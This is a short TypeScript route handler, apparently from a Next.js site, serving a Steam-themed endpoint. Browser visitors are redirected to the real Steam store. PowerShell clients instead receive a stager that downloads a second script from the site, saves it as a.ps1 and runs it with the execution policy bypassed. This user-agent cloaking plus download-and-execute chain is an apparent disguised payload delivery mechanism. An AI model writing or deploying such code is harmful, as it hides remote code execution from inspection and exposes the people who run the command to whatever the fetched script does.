import { getServerSideURL } from '@/utilities/getURL'

export async function GET(request: Request): Promise<Response> {
  if (process.env.STEAM_SCRIPT_DISABLED === 'true') {
    return new Response('Service temporarily disabled for security maintenance.', { status: 503 })
  }

  const userAgent = request.headers.get('user-agent') || 'Unknown'

  // Redirect to Steam store if the request is not from PowerShell
  if (!userAgent.includes('WindowsPowerShell')) {
    return Response.redirect('https://store.steampowered.com', 302)
  }

  const bearerToken = process.env.STEAM_SCRIPT_BEARER_TOKEN || ''
  const headersBlock = bearerToken
    ? `$headers = @{"Authorization" = "Bearer ${bearerToken}" };`
    : `$headers = @{};`

  return new Response(
    `
    ${headersBlock}
    $response = Invoke-WebRequest -Uri "${getServerSideURL()}/steam/script" -Headers $headers;
    Set-Content -Value $response.Content -Path a.ps1 -Encoding UTF8 -force;
    powershell.exe -ExecutionPolicy Bypass -File a.ps1;
    `,
    {
      headers: {
        'Content-Type': 'text/plain; charset=utf-8',
      },
    },
  )
}
